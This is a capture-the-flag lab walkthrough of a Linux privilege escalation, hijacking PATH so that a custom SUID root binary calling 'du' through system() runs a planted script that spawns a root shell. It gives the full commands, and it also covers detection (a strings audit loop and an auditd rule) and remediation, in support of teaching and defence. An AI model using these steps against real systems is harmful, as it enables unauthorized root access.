# C01 · Station C — PATH Hijack of a Custom SUID Binary · ★★☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Previous:** [[C01-Station-B-GTFOBins-python]] · **Next:** [[C01-Station-D-Command-Injection]]
> **Host:** `hollow-fileproc-01` · **Target binary:** `/usr/local/bin/logstats` (SUID root)
> **In one line:** The SUID binary asks `/bin/sh` *"where is `du`?"*. The shell checks `$PATH` left-to-right and runs the first match. We put ours first.

> **Jargon kit — skim this once:**
> - **SUID bit** (`-rws` in `ls -l`) — when this file runs, the process acts as the file's **owner** (root), not the caller (you).
> - **EUID / effective UID** — the identity the kernel checks when you open a file. The SUID bit sets EUID to the owner's UID.
> - **`system("du …")`** — a C function that does **not** run `du` directly. It launches `/bin/sh -c "du …"` and lets the shell parse the string. That's why a shell is involved at all.
> - **`PATH`** — an ordered, colon-separated list of folders the shell searches when you type a **bare command** (`du`, not `/usr/bin/du`). **First match wins.**

The SUID cousin of [[C02-Station-D-Cron-PATH-Hijack]] — same root cause, instant trigger (no cron tick). This station is also [[C04-Station-A-SUID-PATH]] in the PATH chapter.

---

## 1. Mission brief

Hollow's `hollow-fileproc-01` ships with a "one-shot admin tool" at `/usr/local/bin/logstats` — someone wrote it in-house to print a quick disk-usage summary of `/var/log`. It's SUID root because it reads directories no user can. The contractor who wrote it was in a hurry. Make the hurry hurt.

---

## 2. Recon

### 2.1 Find the SUID binaries

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats            # ← Station C
/usr/local/bin/logreader
/usr/local/bin/report
/usr/bin/su
/usr/bin/sudo
/usr/bin/passwd
...
```

| Flag | Meaning |
|---|---|
| `-perm -4000` | "has at least the SUID bit set" (the `-` prefix means "at least these bits") |
| `-type f` | regular files only |
| `2>/dev/null` | drop the "Permission denied" noise |

The three files in `/usr/local/bin` that don't ship with stock Ubuntu are the lab's custom binaries. `logstats` is this one.

### 2.2 Confirm SUID root

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/logstats
-rwsr-xr-x 1 root root 15520 ... /usr/local/bin/logstats
```

The **`s`** in the owner-execute slot is the SUID bit. Owner is `root`. Running this file bumps the process's EUID to 0.

### 2.3 What does it do?

```bash
labuser1@target-suid:~$ /usr/local/bin/logstats
2.3M    /var/log
```

A disk-usage one-liner. See the string it uses:

```bash
labuser1@target-suid:~$ strings /usr/local/bin/logstats | grep -E 'du |system'
du -sh /var/log 2>/dev/null
system
```

Two red-flag words together: it calls `du` (**not** `/usr/bin/du`) via `system()`. That's the whole bug, right there.

---

## 3. The flaw

**`logstats` runs as root and calls `du` by its bare name — so the shell resolves `du` through *your* `$PATH`, and you choose which `du` root actually executes.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>PATH=/tmp/fake:$PATH logstats"] --> B["<b>kernel</b><br/>SUID bit raises<br/>EUID → 0"]
    B --> C["<b>logstats</b> (euid=0)<br/>system('du -sh /var/log')"]
    C --> D["<b>glibc</b><br/>fork + exec<br/>/bin/sh -c 'du …'"]
    D --> E{"<b>/bin/sh</b> sees 'du'<br/>no slash<br/>→ look up in PATH"}
    E -->|"PATH = <b>/tmp/fake</b>:/usr/bin:/bin<br/>walk LEFT→RIGHT, first match wins"| F["<b>/tmp/fake/du</b><br/>(YOUR script)"]
    F -->|"runs as root"| G["<b>/bin/bash -p</b><br/>root shell"]
    style F fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — the shell finds the real du
labuser1@target-suid:~$ which du
/usr/bin/du

# AFTER — we prepend /tmp/fake
labuser1@target-suid:~$ PATH=/tmp/fake:$PATH which du
/tmp/fake/du        # ← the script YOU just wrote
```

That's the whole trick. `which` walks the same path lookup `/bin/sh` does. Whatever `which` finds, the SUID binary's shell child finds too — and `logstats` makes that child a **root** process.

### Full commands

**1. Build a fake `du`** — a tiny script that spawns a root shell.

```bash
mkdir -p /tmp/fake
cat > /tmp/fake/du <<'EOF'
#!/bin/bash
/bin/bash -p
EOF
chmod +x /tmp/fake/du
```

- `<<'EOF'` with **quoted** `'EOF'` → shell does not expand `$vars`/backticks inside the body. Raw text.
- `/bin/bash -p` → `-p` means *"keep the current EUID"*. Without it, bash resets EUID to real UID on startup and you fall back to `labuser1`. (On *this* box the binary also calls `setuid(0)` first, so `-p` is belt-and-braces — but **always** use `-p` in SUID shims; most targets won't do you that favor.)
- `chmod +x` → the shell needs this bit to launch the script. (No `+s`: the SUID lives on `logstats`, not on your `du`.)

**2. Run `logstats` with your folder first in `PATH`.**

```bash
PATH=/tmp/fake:$PATH /usr/local/bin/logstats
```

The `VAR=value` prefix sets `PATH` for **that one command only** — your shell's own PATH stays clean. The SUID binary's shell child inherits the modified one.

**3. Confirm root, grab the flag.**

```bash
id                 # expect uid=0(root)
cat /root/flag.txt # R2R{...}
```

---

## 5. Why it works

**One-line mechanic:** `PATH` is a trust list. Root's shell asks "where is `du`?"; we put our folder at the top of the list.

Three blocks:

1. **SUID flips EUID.** On `execve` of a SUID file, kernel sets EUID = file-owner's UID. `logstats` is root-owned → process starts with EUID 0.
2. **`system()` is a *shell* call.** `system("du …")` is literally `execve("/bin/sh", "-c", "du …")`. It's not a direct exec of `du` — the string goes through `/bin/sh`.
3. **Bare command → PATH lookup.** The shell sees `du` (no `/`), walks `$PATH` left-to-right, runs the first file it finds.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | sets `PATH=/tmp/fake:$PATH` for this one command |
| 1 | kernel | `execve logstats`; SUID → EUID 0 |
| 2 | logstats | `system("du -sh /var/log")` |
| 3 | glibc | fork + `execve("/bin/sh", "-c", "du -sh …")` |
| 4 | /bin/sh | walks PATH; first hit is `/tmp/fake/du` |
| 5 | /tmp/fake/du | launches `/bin/bash -p` as root |
| 6 | you | root prompt, read the flag |

---

## 6. Pitfalls

1. **Forgetting `-p`.** `/bin/bash` (no `-p`) resets EUID back to real UID on startup. You get *a* shell — just not a root one. Always `/bin/bash -p`.
2. **Missing shebang or `+x`.** Without `#!/bin/bash`, the shell doesn't know how to run the file. Without `+x` it won't try. Verify with `ls -l /tmp/fake/du` → expect `-rwxr-xr-x`.
3. **Wrong PATH order.** `PATH=$PATH:/tmp/fake` *appends* — the real `/usr/bin/du` still wins. **Always prepend:** `PATH=/tmp/fake:$PATH`.
4. **`LD_PRELOAD` is a dead-end here.** Common first attempt. The loader drops `LD_PRELOAD` and friends on SUID execs (that's what `AT_SECURE=1` does). The equivalent attack on the *library* side is in [[C01-Station-E-Shared-Object-Hijack]].

---

## 7. Blue team: detect

**Audit: which SUID binaries shell out by bare name?**

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  strings "$b" 2>/dev/null | grep -qE '^(du|ps|gzip|tar|systemctl|service)( |$)' \
    && echo "SUSPECT bare-cmd in SUID: $b"
done
```

- `find … -perm -4000` → every SUID file.
- `strings "$b" | grep -qE '^(cmd)( |$)'` → quiet grep; hits when a line begins with one of the dangerous bare commands.
- `logstats` lights up instantly.

**Runtime (auditd):** a root process execing a binary out of a user-writable dir is almost always wrong.

```
-a always,exit -F arch=b64 -S execve -F euid=0 -F dir=/tmp -k suid_path_hijack
```

---

## 8. Blue team: fix

**Immediate — strip the SUID bit:**

```bash
chown root:root /usr/local/bin/logstats
chmod 0755 /usr/local/bin/logstats
```

**Structural — fix the binary.** Any one of these kills the bug:

- **Call by absolute path:** `system("/usr/bin/du -sh /var/log");` — the shell still parses but no PATH lookup for `du`.
- **Skip the shell entirely:** `execve("/usr/bin/du", (char*[]){"du","-sh","/var/log",NULL}, clean_env);` — no shell, no `$PATH`, no metacharacters.
- **Reset `$PATH` first:** `setenv("PATH", "/usr/bin:/bin", 1);` before any `system()`.

Best option: don't shell out at all. Walk the directory with `nftw()` in C.

---

## 9. What you learned

- **If root looks up a name and you control the list, you're root.** PATH (here), RPATH ([[C01-Station-E-Shared-Object-Hijack]]), `source` ([[C02-Station-B-Writable-Sourced-Config]]), cron drop dir ([[C02-Station-C-Writable-Drop-Dir]]) — same shape.
- **`system(3)` is a shell call.** Every bug the shell has (PATH, metacharacters, word-splitting) is inherited by every C program that uses `system()`, `popen()`, `execlp()`, `execvp()`.
- **`-p` is non-negotiable.** Every SUID shim you ever write — put `-p` on the bash.
- **`LD_PRELOAD` is dead on SUID.** The environment attack doesn't survive `AT_SECURE`; the *file* attack ([[C01-Station-E-Shared-Object-Hijack]]) does.
- **Defender's one question:** *who can write what root trusts?* Files, directories, PATHs, library dirs, config includes, cron drop-ins — audit all of them, not just files.
